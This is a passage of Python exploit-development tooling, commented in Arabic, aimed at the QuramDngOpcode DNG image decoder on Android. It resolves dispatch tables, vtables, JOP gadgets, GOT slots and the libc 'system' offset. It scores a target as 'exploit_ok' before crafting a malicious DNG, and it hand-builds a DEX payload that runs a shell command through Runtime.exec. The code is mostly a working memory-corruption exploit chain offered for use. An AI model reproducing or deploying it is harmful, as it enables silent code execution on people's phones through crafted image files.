                continue
            if ((w >> 5) & 0x1F) == rt and ((w >> 16) & 0x1F) == rt:
                continue
            add = (o - g, w)
            break
        if add is None:
            continue
        aoff, w = add
        xa, xb = (w >> 5) & 0x1F, (w >> 16) & 0x1F
        src = None
        for j in range(aoff - 4, aoff - 49, -4):
            if j < lo:
                break
            l = _w(raw, j)
            if (l & 0xFFE0FC00) not in (0x38606800, 0x38E06800, 0x39E06800,
                                        0xB8607800, 0xB8A07800, 0xB8207800):
                continue
            if (l & 0x1F) != rt:
                continue
            if {((l >> 5) & 0x1F), ((l >> 16) & 0x1F)} == {xa, xb}:
                src = j
                break
        if src is None:
            continue
        table = _resolve_reg(e, src, xa)
        base = _resolve_reg(e, src, xb)
        if table and base and tlo <= table < thi and tlo <= base < thi:
            return base, table, 16
    return None, None, 0


def dispatch_vtables(e, handlers, runs):
    """يستنتج vt_* من الجدول: vtable تبدأ بمعالجها، والترتيب تصاعدي."""
    starts = {}
    for run in runs:
        if plausible_vt(e, run[0][0]):
            starts.setdefault(run[0][1], run[0][0])
    idx = sorted(handlers)
    for i in idx:
        for j in idx:
            if j <= i:
                continue
            for k in idx:
                if k <= j:
                    continue
                a = starts.get(handlers[i])
                b = starts.get(handlers[j])
                c = starts.get(handlers[k])
                if a and b and c:
                    return {"TrimBounds": a, "MapTable": b, "DeltaPerColumn": c}
    return {}


_RELAXED = {}


def find_vtables_relaxed(e, needle=b"QuramDngOpcode"):
    """يجد vtables لـ QuramDngOpcode* بدون symtab: اسم -> typeinfo -> vtable."""
    out = {}
    pools = [x for x in e.secs
             if x["type"] in (1, 14) and x["size"] and x["addr"]
             and x["size"] <= 0x40000]
    hits, pos = [], 0
    while True:
        i = e.raw.find(needle, pos)
        if i < 0:
            break
        hits.append(i)
        pos = i + 1
    for i in hits:
        nm = e._z(i)
        cls = nm.split("QuramDngOpcode", 1)[1] if "QuramDngOpcode" in nm else ""
        if cls not in CLS:
            continue
        for back in range(0, 3):
            if back and not e.raw[i - back:i].isdigit():
                continue
            try:
                nameva = e.off2va(i - back)
            except ValueError:
                continue
            for sec in pools:
                for k in range(sec["size"] // 8):
                    va = sec["addr"] + k * 8
                    try:
                        if e.q(va) != nameva:
                            continue
                    except ValueError:
                        break
                    ti = va - 8
                    try:
                        if not valid_rtti(e, ti):
                            continue
                    except Exception:
                        continue
                    for vt in vtables_after(e, ti):
                        out.setdefault(cls, []).append((ti, vt))
    for k in out:
        out[k].sort(key=lambda x: x[1])
    return out


def _relaxed_cache(e):
    got = getattr(e, "_relaxed", None)
    if got is None:
        got = e._relaxed = find_vtables_relaxed(e)
    return got


def alias_ink(g):
    """ink64 و ink_data64 يستخدمان نفس الكاشف — إن غاب أحدهما نسخ الآخر."""
    if not g.get("ink64") and g.get("ink_data64"):
        g["ink64"] = g["ink_data64"]
        return True
    return False


def arm_dispatch(e):
    """موزّع أوبكودات ARM32:
    sub r0,r1,#1 / cmp r0,#0xc / bhi / add r1,pc,#4 / ldr r0,[r1,r0,lsl#2] /
    add pc,r1,r0. يعيد (قاعدة الجدول، {id: handler})."""
    raw, text = e.raw, e.sec(".text")
    if not text:
        return None
    t0 = e.va2off(text["addr"])
    t1 = t0 + text["size"]
    for o in range(t0, t1 - 24, 4):
        if _w(raw, o) != 0xE2410001:
            continue
        if (_w(raw, o + 4) & 0xFFFFF000) != 0xE3500000:
            continue
        if (_w(raw, o + 8) & 0xFF000000) != 0x8A000000:
            continue
        if _w(raw, o + 12) != 0xE28F1004 or _w(raw, o + 16) != 0xE7910100:
            continue
        if _w(raw, o + 20) != 0xE081F000:
            continue
        base = (e.off2va(o + 12) + 12) & 0xFFFFFFFF
        try:
            to = e.va2off(base)
        except ValueError:
            continue
        out = {}
        for i in range(13):
            if to + (i + 1) * 4 > len(raw):
                break
            d = struct.unpack_from("<i", raw, to + i * 4)[0]
            out[i + 1] = (base + d) & 0xFFFFFFFF
        return base, out
    return None


def arm_vtable_of(e, handler, names):
    """vtable الحالة: بالرمز _ZTV إن وُجد، وإلا بـ ldr rX,[pc,#imm] قبل
    str r1,[r0],#0x18."""
    syms = e.syms()
    for nm in names:
        for k, v in syms.items():
            if k.split("@")[0] == nm:
                return (v + 8) & 0xFFFFFFFF
    text = e.sec(".text")
    try:
        ho = e.va2off(handler)
    except ValueError:
        return None
    for j in range(0, 0x40, 4):
        w = _w(e.raw, ho + j)
        if (w & 0xFFFFF000) != 0xE59F0000:
            continue
        try:
            va = e.q((handler + 8 + (w & 0xFFF)) & 0xFFFFFFFF) & 0xFFFFFFFF
            first = e.q(va) & 0xFFFFFFFF
        except (ValueError, struct.error):
            continue
        if text and text["addr"] <= va < text["addr"] + text["size"]:
            continue
        if text and text["addr"] <= first < text["addr"] + text["size"]:
            return va
    return None


def arm_resolve(path):
    """مسارات ARM32: لا رموز _ZTI معتمدة؛ الجدول هو الحاكم."""
    e = Elf32(path)
    r = {"path": str(path), "lib_path": str(path), "arch": "armeabi-v7a",
         "sets": {}, "notes": [], "confidence": None, "opcodes": {}}
    got = arm_dispatch(e)
    if not got:
        r["notes"].append("لا جدول قفز ARM32 مطابق")
        return r, e
    base, hs = got
    r["notes"].append(f"jump table {base:#x} ({len(hs)} مدخل)")
    for i, va in hs.items():
        cls, alloc, names = ARM_OPCODES[i]
        vt = arm_vtable_of(e, va, names)
        r["opcodes"][i] = {"class": cls, "alloc": alloc, "handler": va, "vtable": vt}
        if cls in CLS and vt:
            r["sets"][f"vt_{cls}"] = vt
            r["confidence"] = "dispatch-arm"
    for oid, cls in ((6, "TrimBounds"), (7, "MapTable"), (11, "DeltaPerColumn")):
        if hs.get(oid):
            r["sets"][f"handler.{cls}"] = hs[oid]
    for c in CLS:
        v = r["sets"].get(f"vt_{c}")
        if v:
            try:
                r["sets"]["leak_base"] = e.q(v) & 0xFFFFFFFF
            except (ValueError, struct.error):
                r["notes"].append(f"{c}: q({v:#x}) غير مقروء")
    a, b = r["sets"].get("vt_TrimBounds"), r["sets"].get("vt_MapTable")
    if a and b:
        r["sets"]["vt_same_64k"] = int((a ^ b) < 0x10000)
    return r, e


def resolve_addresses(path, rtti_hint=None, jt=None, jb=None):
    e = Elf(path)
    r = {"path": str(path), "lib_path": str(path), "sets": {}, "rtti": {},
         "notes": [], "confidence": None}
    text = e.sec(".text")
    if not text:
        raise ValueError("no .text")
    tlo, thi = text["addr"], text["addr"] + text["size"]
    t0, t1 = e.va2off(tlo), e.va2off(tlo) + text["size"]

    handlers = {}
    if jt and jb:
        handlers = jump_handlers(e, jt, jb)
        r["notes"].append(f"jump table given {jt:#x} base {jb:#x}")
    else:
        b, t, n = find_jump_table(e, t0, t1)
        if b and t:
            handlers = jump_handlers(e, t, b, n)
            r["notes"].append(f"jump table auto {t:#x} base {b:#x}")

    runs = ptr_runs(e)
    vt = {}
    if handlers:
        dsp = dispatch_vtables(e, handlers, runs)
        for c in CLS:
            if c in dsp:
                vt[c] = dsp[c]
                r["confidence"] = "dispatch"
                r["notes"].append(f"{c}: dispatch -> {dsp[c]:#x}")
        for idx, cls in ((5, "TrimBounds"), (6, "MapTable"),
                         (10, "DeltaPerColumn")):
            if handlers.get(idx):
                r["sets"][f"handler.{cls}"] = handlers[idx]
        if not dsp:
            r["notes"].append(f"jump table {len(handlers)} handlers, no ordered vt triple")
    for c in CLS:
        if c in vt:
            continue
        ztv = find_ztv(e, c)
        if ztv:
            vt[c] = ztv + 16
            r["confidence"] = "ztv"
            r["notes"].append(f"{c}: _ZTV {ztv:#x} -> {ztv + 16:#x}")
            continue
        cands = []
        ti = find_rtti(e, c)
        if ti:
            r["notes"].append(f"{c}: rtti by symtab {ti:#x}")
        else:
            ti = rtti_by_ptr(e, c)
            if ti:
                r["notes"].append(f"{c}: rtti by ptr {ti:#x}")
            else:
                ti = rtti_by_name(e, c)
                if ti:
                    r["notes"].append(f"{c}: rtti by name {ti:#x}")
        if ti:
            r["rtti"][c] = ti
            cands = vtables_after(e, ti)
            r["notes"].append(f"{c}: {len(cands)} plausible vtable(s)")
        if rtti_hint and c == "DeltaPerColumn":
            cands = vtables_after(e, rtti_hint) + cands
        if not cands:
            rel = _relaxed_cache(e).get(c) or []
            if rel:
                r["rtti"].setdefault(c, rel[0][0])
                cands = [vt for _, vt in rel]
                r["notes"].append(f"{c}: relaxed scan -> {len(cands)} vtable(s)")
        if cands:
            vt[c] = cands[0]
            r["confidence"] = r["confidence"] or "rtti"
    for c, v in vt.items():
        r["sets"][f"vt_{c}"] = v
    # leak_base = q(vt_TrimBounds) تحديدًا؛ كتابته داخل الحلقة كانت تترك
    # قيمة آخر صنف (DeltaPerColumn) وتكسر قيد الصفحة الواحدة.
    tv = vt.get("TrimBounds")
    if tv:
        try:
            r["sets"]["leak_base"] = e.q(tv)
        except ValueError:
            r["notes"].append(f"TrimBounds: q({tv:#x}) unreadable")
    else:
        r["notes"].append("leak_base needs vt_TrimBounds")
    if r["sets"].get("vt_TrimBounds") and r["sets"].get("vt_MapTable"):
        r["sets"]["vt_same_64k"] = int(
            (r["sets"]["vt_TrimBounds"] ^ r["sets"]["vt_MapTable"]) < 0x10000)
    else:
        r["notes"].append("vt_same_64k needs both TrimBounds and MapTable")

    sigs = load_sigs()
    g = {}
    for k in GADGET_KEYS:
        for pat in sigs.get(k, []):
            o = scan(e.raw, pat, t0, t1)
            if o >= 0:
                g[k] = e.off2va(o)
                break
        if k not in g:
            o = FINDERS[k](e.raw, t0, t1)
            if o >= 0:
                g[k] = e.off2va(o)
    if alias_ink(g):
        r["notes"].append("ink64 aliased from ink_data64 (same finder)")
    if g.get("ink64") and g.get("ink64") == g.get("ink_data64"):
        r["notes"].append("ink64 == ink_data64 (same finder hit)")
    for k, v in g.items():
        r["sets"][f"gadget.{k}"] = v
        try:
            off = e.va2off(v)
        except ValueError:
            continue
        for j in range(0, 24, 4):
            w = _w(e.raw, off + j)
            if (w & 0xFFC00000) == LDR_X:
                imm = ((w >> 10) & 0xFFF) * 8
                if imm:
                    r["sets"][f"got.{k}"] = imm
                break
    for gk, want in (("check_ihdr", "check_fp"),):
        if r["sets"].get(f"got.{gk}") is not None:
            r["sets"].setdefault(f"got.{want}", r["sets"][f"got.{gk}"])
    rels = e.relocs()
    for want, key in GOT_KEYS.items():
        if r["sets"].get(f"got.{key}") is not None:
            continue
        for name, va in rels.items():
            if name.split("@")[0] == want:
                r["sets"][f"got.{key}"] = va
                break
    return r


def libc_offsets(path):
    try:
        e = Elf(path)
    except Exception as ex:
        return {"error": f"{type(ex).__name__}: {ex}"}
    s = e.syms()
    get = sysm = None
    for k, v in s.items():
        if k.split("@")[0] == "__system_property_get" and get is None:
            get = v
        if k.split("@")[0] == "system" and sysm is None:
            sysm = v
    if not (get and sysm):
        return {"error": "missing exports"}
    return dict(sysprop_off=get, system_delta=sysm - get)


CORE_GAPS = ("vt_TrimBounds", "vt_MapTable", "vt_DeltaPerColumn")
AUX_GAPS = (("got", ("check_fp", "write_ihdr", "read_data", "sysprop")),
            ("gadget", GADGET_KEYS),
            ("libc", ("system_delta", "sysprop_off")))


def core_gaps(t):
    return [k for k in CORE_GAPS if not t.get(k)]


def aux_gaps(t):
    out = []
    for grp, keys in AUX_GAPS:
        d = t.get(grp) or {}
        for k in keys:
            if d.get(k) is None:
                out.append(f"{grp}.{k}")
    return out


def derive(t):
    """leak_base و vt_same_64k مشتقّان: يُحسبان ولا يُطلبان من المستخدم."""
    if not t.get("leak_base") and t.get("vt_TrimBounds") and t.get("lib_path"):
        try:
            t["leak_base"] = load_elf(t["lib_path"]).q(t["vt_TrimBounds"])
        except Exception:
            pass
    a, b = t.get("vt_TrimBounds"), t.get("vt_MapTable")
    if a and b:
        t["vt_same_64k"] = int((a ^ b) < 0x10000)
    return t


def exploit_gaps(t):
    derive(t)
    return core_gaps(t) + aux_gaps(t)


def target_state(t):
    """complete = لا gaps إطلاقًا؛ core_ok = الأساسيات موجودة.

    exploit_ok صار صارمًا: يستلزم core_ok + صفر مشاكل تحقق + صفر نواقص
    مساعدة (aux_gaps). قبل ذلك كان يتجاهل aux_gaps، فيمرّر هدفًا ناقص
    gadget/got/libc ويطبع full=True ثم يبني DNG بلا بلوك JOP إطلاقًا.
    """
    derive(t)
    if os.environ.get("QTRUST"):
        t["trust_vt"] = 1
    t["gaps"] = exploit_gaps(t)
    t["core_gaps"] = core_gaps(t)
    t["aux_gaps"] = aux_gaps(t)
    t["complete"] = not t["gaps"]
    t["core_ok"] = not t["core_gaps"]
    t["problems"] = verify_sets(t)
    t["exploit_ok"] = bool(t["complete"] and t["core_ok"] and not t["problems"])
    if t["exploit_ok"]:
        t["state"] = "ready"
    elif t["core_gaps"]:
        t["state"] = "incomplete"
    elif t["problems"]:
        t["state"] = "rejected"
    else:
        t["state"] = "core_only"
    return t

def vt_owner(e, vt):
    """الصنف المالك لـ vtable عبر typeinfo. None = لا typeinfo (مجرّد)."""
    w = 4 if getattr(e, "is32", False) else 8
    if vt < w:
        return None
    try:
        ti = e.q(vt - w)
    except ValueError:
        return None
    if not ti:
        return None
    try:
        nm = e._zva(e.q(ti + w))
    except (ValueError, IndexError):
        return None
    m = re.search(r"QuramDngOpcode([A-Za-z0-9_]+)", nm or "")
    return m.group(1) if m else None


def vt_entries(e, vt, n=48):
    """أول n مدخل في vtable، حتى أول صفر أو خطأ قراءة."""
    w = 4 if getattr(e, "is32", False) else 8
    out = []
    for i in range(n):
        try:
            v = e.q(vt + i * w)
        except ValueError:
            break
        if not v:
            break
        out.append(v)
    return out


def verify_sets(t, e=None):
    """يثبت صلاحية القيم لا وجودها. يرجع قائمة مشاكل."""
    bad = []
    if e is None:
        lp = t.get("lib_path")
        if not lp or not Path(lp).exists():
            return ["lib_path missing"]
        try:
            e = load_elf(lp)
        except Exception as ex:
            return [f"lib_path unreadable: {type(ex).__name__}"]
    text = e.sec(".text")
    if not text:
        return ["lib has no .text"]
    lo, hi = text["addr"], text["addr"] + text["size"]

    def in_text(v, what):
        try:
            e.va2off(v)
        except ValueError:
            bad.append(f"{what} {v:#x} unmapped")
            return
        if not (lo <= v < hi):
            bad.append(f"{what} {v:#x} outside .text")

    def mapped(v, what):
        try:
            e.va2off(v)
        except ValueError:
            bad.append(f"{what} {v:#x} unmapped")

    ev = t.setdefault("vt_evidence", {})
    for c in CLS:
        v = t.get(f"vt_{c}")
        if not v:
            continue
        mapped(v, f"vt_{c}")
        if not t.get("trust_vt"):
            try:
                if not plausible_vt(e, v):
                    bad.append(f"vt_{c} {v:#x} not plausible")
            except Exception:
                bad.append(f"vt_{c} {v:#x} unreadable")
        # بنية صحيحة لا تثبت أن هذه vtable الصنف الصحيح: (أ) typeinfo إن
        # وُجد يجب أن يحمل الاسم نفسه، (ب) وإلا فيجب أن تحمل الـ vtable
        # معالج الصنف القادم من جدول التوزيع.
        owner = None if t.get("trust_vt") else vt_owner(e, v)
        h = (t.get("handler") or {}).get(c)
        if owner is not None:
            ev[c] = "typeinfo"
            if owner != c:
                bad.append(f"vt_{c} {v:#x} يحمل typeinfo للصنف {owner}")
        elif h is not None:
            ev[c] = "handler"
            if h not in vt_entries(e, v):
                bad.append(f"vt_{c} {v:#x} لا يحتوي معالج الصنف {h:#x}")
        else:
            ev[c] = "structural-only"
    lb = t.get("leak_base")
    if lb:
        mapped(lb, "leak_base")
        tv = t.get("vt_TrimBounds")
        if tv:
            try:
                real = e.q(tv)
            except ValueError:
                real = None
            if real is not None and lb != real:
                bad.append(f"leak_base {lb:#x} != q(vt_TrimBounds) {real:#x}")
    three = [t.get(f"vt_{c}") for c in CLS]
    if all(three) and len(set(three)) == 3:
        if not (three[0] < three[1] < three[2]):
            bad.append(f"vt order {[hex(x) for x in three]} not Trim<Map<Delta")
        st = 4 if getattr(e, "is32", False) else 8
        for c, v in (() if t.get("trust_vt") else zip(CLS, three)):
            n = ext = 0
            for i in range(48):
                try:
                    w = e.q(v + i * st)
                except ValueError:
                    break
                if not w:
                    break
                if lo <= w < hi:
                    n += 1
                else:
                    ext += 1
                    if ext > 24:
                        break
            if n < 5:
                bad.append(f"vt_{c} {v:#x} has {n} text entries (need >=5)")
    if t.get("vt_TrimBounds") and t.get("vt_MapTable"):
        real = int((t["vt_TrimBounds"] ^ t["vt_MapTable"]) < 0x10000)
        if real != int(t.get("vt_same_64k") or 0):
            bad.append(f"vt_same_64k stored {t.get('vt_same_64k')} real {real}")
        if not real and (t.get("slide_pages") or 0) < 64:
            bad.append("vt_TrimBounds/vt_MapTable في صفحتي 64K — ارفع slide_pages")
    for k in GADGET_KEYS:
        v = (t.get("gadget") or {}).get(k)
        if v:
            in_text(v, f"gadget.{k}")
    for k, v in (t.get("got") or {}).items():
        if v is None:
            bad.append(f"got.{k} null")
            continue
        okv = 0 <= v < len(e.raw)
        if not okv:
            try:
                e.va2off(v)
                okv = True
            except ValueError:
                okv = any(va <= v < va + ms for va, ms in getattr(e, "ranges", []))
                okv = okv or any(s["addr"] <= v < s["addr"] + s["size"]
                                 for s in e.secs if s["size"])
        if not okv:
            bad.append(f"got.{k} {v:#x} خارج الملف والشرائح")
    libc = t.get("libc") or {}
    sd, so = libc.get("system_delta"), libc.get("sysprop_off")
    if sd is not None:
        if sd == 0:
            bad.append("libc.system_delta zero")
        elif abs(sd) > 0x400000:
            bad.append(f"libc.system_delta {sd:#x} implausible")
    if so is not None and so <= 0:
        bad.append("libc.sysprop_off zero")
    idn = t.get("identity") or {}
    if idn.get("verdict") == "mismatch" and not t.get("identity_allow"):
        for d_ in (idn.get("diffs") or [])[:4]:
            bad.append(f"lib identity: {d_}")
    return bad


def apply_sets(t, items):
    for it in items:
        k, _, v = it.partition("=")
        k = k.strip()
        if not v:
            sys.exit(f"--set يحتاج key=value: {it!r}")
        n = int(v, 0)
        if "." in k:
            a, b = k.split(".", 1)
            if not isinstance(t.get(a), dict):
                t[a] = {}
            t[a][b] = n
        else:
            t[k] = n
    return target_state(t)


def _uleb(n):
    out = bytearray()
    while True:
        b = n & 0x7F
        n >>= 7
        if n:
            out.append(b | 0x80)
        else:
            out.append(b)
            break
    return bytes(out)

def build_dex(cls="Q"):
    d_cls = f"L{cls};"
    S = ["V", "I", "()I", "()V", "(I)V", d_cls, cls, "main", "sh",
         "[Ljava/lang/String;", "Ljava/lang/String;",
         "Landroid/graphics/BitmapFactory;", "decodeFile",
         "Landroid/graphics/Bitmap;", "getWidth", "getHeight",
         "Ljava/lang/System;", "out", "Ljava/io/PrintStream;", "println",
         "Ljava/lang/Object;", "(Ljava/lang/String;)Landroid/graphics/Bitmap;",
         "Ljava/lang/Runtime;", "Ljava/lang/Process;",
         "()Ljava/lang/Runtime;", "([Ljava/lang/String;)Ljava/lang/Process;",
         "getRuntime", "exec", "waitFor"]
    S = sorted(set(S))
    si = {s: i for i, s in enumerate(S)}
    t = lambda s: si[s]
    for _nm in ("decodeFile", "getWidth", "getHeight", "println",
                "getRuntime", "exec", "waitFor", "out", "main", "sh"):
        assert _nm in si, f"string table missing {_nm!r}"

    types = sorted({t(x) for x in (d_cls, "[Ljava/lang/String;", "V", "I",
                                   "Ljava/lang/String;",
                                   "Landroid/graphics/BitmapFactory;",
                                   "Landroid/graphics/Bitmap;",
                                   "Ljava/lang/System;",
                                   "Ljava/io/PrintStream;",
                                   "Ljava/lang/Object;",
                                   "Ljava/lang/Runtime;",
                                   "Ljava/lang/Process;")})
    ti = {v: i for i, v in enumerate(types)}
    TY = lambda s: ti[t(s)]

    protos = sorted({(TY("V"), ()), (TY("I"), ()), (TY("V"), (TY("I"),)),
                     (TY("V"), (TY("[Ljava/lang/String;"),)),
                     (TY("Landroid/graphics/Bitmap;"),
                      (TY("Ljava/lang/String;"),)),
                     (TY("Ljava/lang/Runtime;"), ()),
                     (TY("Ljava/lang/Process;"), (TY("[Ljava/lang/String;"),))},
                    key=lambda p: (p[0], p[1]))
    pi = {p: i for i, p in enumerate(protos)}
    P = lambda ret, par=(): pi[(TY(ret), tuple(TY(x) for x in par))]

    fields = sorted({(TY("Ljava/lang/System;"), t("out"),
                      TY("Ljava/io/PrintStream;"))})
    fi = {f: i for i, f in enumerate(fields)}
    F = lambda c, n, ty: fi[(TY(c), t(n), TY(ty))]

    methods = sorted({
        (TY("Landroid/graphics/BitmapFactory;"), t("decodeFile"),
         P("Landroid/graphics/Bitmap;", ("Ljava/lang/String;",))),
        (TY("Landroid/graphics/Bitmap;"), t("getWidth"), P("I")),
        (TY("Landroid/graphics/Bitmap;"), t("getHeight"), P("I")),
        (TY("Ljava/io/PrintStream;"), t("println"), P("V", ("I",))),
        (TY(d_cls), t("main"), P("V", ("[Ljava/lang/String;",))),
        (TY("Ljava/lang/Runtime;"), t("getRuntime"), P("Ljava/lang/Runtime;")),
        (TY("Ljava/lang/Runtime;"), t("exec"),
         P("Ljava/lang/Process;", ("[Ljava/lang/String;",))),
        (TY("Ljava/lang/Process;"), t("waitFor"), P("I")),
    }, key=lambda m: (m[0], m[1], m[2]))
    mi = {m: i for i, m in enumerate(methods)}
    M = lambda c, n, pr: mi[(TY(c), t(n), pr)]

    def insn(fmt, *args):
        out = bytearray()
        for f, a in zip(fmt, args):
            if f == "b":
                out.append(a & 0xFF)
            else:
                out += struct.pack("<H", a & 0xFFFF)
        return bytes(out)

    def inv(kind, idx, regs):
        n = len(regs)
        g = 0
        if n == 5:
            g, regs = regs[4], regs[:4]
        c, d, e, f = (list(regs) + [0, 0, 0, 0])[:4]
        return insn("bHH", kind, n | (g << 4), idx,
                    c | (d << 4) | (e << 8) | (f << 12))

    c4 = lambda a, lit: ((a & 0xF) << 4) | (lit & 0xF)

    dec = M("Landroid/graphics/BitmapFactory;", "decodeFile",
            P("Landroid/graphics/Bitmap;", ("Ljava/lang/String;",)))
    gw = M("Landroid/graphics/Bitmap;", "getWidth", P("I"))
    gh = M("Landroid/graphics/Bitmap;", "getHeight", P("I"))
    pr = M("Ljava/io/PrintStream;", "println", P("V", ("I",)))
    fout = F("Ljava/lang/System;", "out", "Ljava/io/PrintStream;")
    rt = M("Ljava/lang/Runtime;", "getRuntime", P("Ljava/lang/Runtime;"))
    ex = M("Ljava/lang/Runtime;", "exec",
           P("Ljava/lang/Process;", ("[Ljava/lang/String;",)))
    wf = M("Ljava/lang/Process;", "waitFor", P("I"))
    TSTR = TY("[Ljava/lang/String;")

    code = bytearray()
    code += insn("bb", 0x12, c4(0, 0))
    code += insn("bbb", 0x46, 2, 5, 0)
    code += inv(0x71, dec, [2])
    code += insn("b", 0x0c, 3)
    code += inv(0x6e, gw, [3])
    code += insn("b", 0x0a, 1)
    code += insn("bH", 0x62, 1, fout)
    code += inv(0x6e, pr, [1, 1])
    code += inv(0x6e, gh, [3])
    code += insn("b", 0x0a, 1)
    code += insn("bH", 0x62, 1, fout)
    code += inv(0x6e, pr, [1, 1])
    code += insn("bb", 0x12, c4(0, 2))
    code += insn("bbH", 0x23, 0, 0, TSTR)
    code += insn("bb", 0x12, c4(1, 0))
    code += insn("bH", 0x1a, 2, t("sh"))
    code += insn("bbb", 0x4d, 2, 0, 1)
    code += insn("bb", 0x12, c4(1, 1))
    code += insn("bbb", 0x46, 2, 5, 1)
    code += insn("bbb", 0x4d, 2, 0, 1)
    code += inv(0x71, rt, [])
    code += insn("b", 0x0c, 3)
    code += inv(0x6e, ex, [3, 0])
    code += insn("b", 0x0c, 3)
    code += inv(0x6e, wf, [3])
    code += insn("b", 0x0a, 3)
    code += insn("b", 0x0e, 0)
    code_units = len(code) // 2

    buf = bytearray(b"\x00" * 0x70)
    sid_off = len(buf)
    buf += b"\x00" * (4 * len(S))
    tid_off = len(buf)
    buf += b"\x00" * (4 * len(types))
    pid_off = len(buf)
    buf += b"\x00" * (12 * len(protos))
    fid_off = len(buf)
    buf += b"\x00" * (8 * len(fields))
    mid_off = len(buf)
    buf += b"\x00" * (8 * len(methods))
    cdf_off = len(buf)
    buf += b"\x00" * 32

    data_off = len(buf)
    soff = []
    for s in S:
        soff.append(len(buf))
        buf += _uleb(len(s)) + s.encode("utf-8") + b"\x00"
    while len(buf) % 4:
        buf.append(0)
    poff = []
    for ret, par in protos:
        if par:
            poff.append(len(buf))
            buf += struct.pack("<I", len(par))
            for x in par:
                buf += struct.pack("<H", x)
        else:
            poff.append(0)
    while len(buf) % 4:
        buf.append(0)
    code_off = len(buf)
    buf += struct.pack("<HHHHII", 6, 1, 2, 0, 0, code_units)
    buf += code
    while len(buf) % 4:
        buf.append(0)
    cd_off = len(buf)
    buf += _uleb(0) + _uleb(0) + _uleb(1) + _uleb(0)
    buf += _uleb(mi[(TY(d_cls), t("main"), P("V", ("[Ljava/lang/String;",)))])
    buf += _uleb(0x9) + _uleb(code_off)
    while len(buf) % 4:
        buf.append(0)
    map_off = len(buf)
    for ttype, size, off in ((0x0000, 1, 0), (0x0001, len(S), sid_off),
                             (0x0002, len(types), tid_off),
                             (0x0003, len(protos), pid_off),
                             (0x0004, len(fields), fid_off),
                             (0x0005, len(methods), mid_off),
                             (0x0006, 1, cdf_off),
                             (0x2001, len(S), soff[0]),
                             (0x2002, 1, code_off),
                             (0x2000, 1, cd_off)):
        buf += struct.pack("<HHII", ttype, 0, size, off)
    struct.pack_into("<I", buf, 0x34, map_off)

    for i, o in enumerate(soff):
        struct.pack_into("<I", buf, sid_off + 4 * i, o)
    for i, ty in enumerate(types):
        struct.pack_into("<I", buf, tid_off + 4 * i, ty)
    for i, (ret, par) in enumerate(protos):
        struct.pack_into("<III", buf, pid_off + 12 * i, 0, ret, poff[i])
    for i, (c, n, ty) in enumerate(fields):
        struct.pack_into("<HHI", buf, fid_off + 8 * i, c, n, ty)
    for i, (c, n, p) in enumerate(methods):
        struct.pack_into("<HHI", buf, mid_off + 8 * i, c, n, p)
    struct.pack_into("<IIIIIIII", buf, cdf_off, TY(d_cls), 0x1,
                     TY("Ljava/lang/Object;"), 0, 0, 0, 0, cd_off)

    buf[0:8] = b"dex\n035\x00"
    struct.pack_into("<I", buf, 0x24, 0x70)
    struct.pack_into("<I", buf, 0x28, 0x12345678)
    struct.pack_into("<I", buf, 0x38, len(S))
    struct.pack_into("<I", buf, 0x3C, sid_off)
    struct.pack_into("<I", buf, 0x40, len(types))
    struct.pack_into("<I", buf, 0x44, tid_off)
    struct.pack_into("<I", buf, 0x48, len(protos))
    struct.pack_into("<I", buf, 0x4C, pid_off)
    struct.pack_into("<I", buf, 0x50, len(fields))
    struct.pack_into("<I", buf, 0x54, fid_off)
    struct.pack_into("<I", buf, 0x58, len(methods))
    struct.pack_into("<I", buf, 0x5C, mid_off)
    struct.pack_into("<I", buf, 0x60, 1)
    struct.pack_into("<I", buf, 0x64, cdf_off)
    struct.pack_into("<I", buf, 0x68, len(buf) - data_off)
    struct.pack_into("<I", buf, 0x6C, data_off)
    struct.pack_into("<I", buf, 0x20, len(buf))
    buf[0x0C:0x20] = hashlib.sha1(bytes(buf[0x20:])).digest()
    struct.pack_into("<I", buf, 0x08, zlib.adler32(bytes(buf[0x0C:])) & 0xFFFFFFFF)
    return bytes(buf)

TSZ = {1: 1, 2: 1, 3: 2, 4: 4, 5: 8, 6: 1, 7: 1, 8: 2, 9: 4, 10: 8,
       11: 4, 12: 8, 13: 4, 16: 8, 17: 8, 18: 8}
OFFSET_TAGS = {273, 324}
OL_TAGS = (51008, 51009, 51010, 51022)
DNG_TAGS = {50706: "DNGVersion", 50707: "DNGBackwardVersion",
            50708: "UniqueCameraModel", 50710: "CFAPlaneColor",
            50711: "CFALayout", 50713: "BlackLevelRepeatDim",
            50714: "BlackLevel", 50717: "WhiteLevel", 50721: "ColorMatrix1",
            50728: "AsShotNeutral", 50778: "CalibrationIlluminant1",
            50829: "ActiveArea", 51008: "OpcodeList1", 51009: "OpcodeList2",
            51010: "OpcodeList3(alt)", 51022: "OpcodeList3"}


def inspect_tiff_bytes(d, max_ifd=8):
    r = {"size": len(d), "ok": False, "issues": [], "entries": [], "opcodes": {}}
    if d[:4] not in (b"II\x2a\x00", b"MM\x00\x2a"):
        r["issues"].append("not TIFF")
        return r
    le = d[:2] == b"II"
    E = "<" if le else ">"
    U = lambda o: struct.unpack_from(E + "H", d, o)[0]
    V = lambda o: struct.unpack_from(E + "I", d, o)[0]
    r["header"] = d[:4].hex()
    r["file_endian"] = "little" if le else "big"
    try:
        ifd, seen, blobs = V(4), set(), []
    except struct.error:
        r["issues"].append("header truncated")
        return r
    for _ in range(max_ifd):
        if ifd in seen or not (8 <= ifd < len(d) - 2):
            r["issues"].append(f"bad IFD {ifd:#x}")
            break
        seen.add(ifd)
        n = U(ifd)
        for i in range(n):
            o = ifd + 2 + i * 12
            if o + 12 > len(d):
                r["issues"].append("IFD truncated")
                break
            tag, typ, cnt = U(o), U(o + 2), V(o + 4)
            sz = cnt * TSZ.get(typ, 0)
            e = {"tag": tag, "name": DNG_TAGS.get(tag, ""), "type": typ,
                 "count": cnt, "size": sz}
            if not sz:
                r["issues"].append(f"tag {tag} bad type {typ}")
            elif sz <= 4:
                e["inline"] = True
                e["raw"] = d[o + 8:o + 8 + sz].hex()
            else:
                off = V(o + 8)
                e["offset"] = off
                e["inline"] = False
                if off + sz > len(d):
                    r["issues"].append(f"tag {tag} past EOF")
                else:
                    blobs.append((off, sz, tag))
            r["entries"].append(e)
        if ifd + 2 + n * 12 + 4 > len(d):
            break
        nxt = V(ifd + 2 + n * 12)
        if not nxt:
            break
        ifd = nxt
    blobs.sort()
    for (o1, s1, t1), (o2, s2, t2) in zip(blobs, blobs[1:]):
        if o1 == o2 and s1 == s2:
            continue
        if o1 + s1 > o2:
            r["issues"].append(f"overlap {t1}/{t2}")
    tags = {e["tag"]: e for e in r["entries"]}

    def val(tag):
        e = tags.get(tag)
        if not e or not e.get("inline") or e["type"] not in (3, 4):
            return None
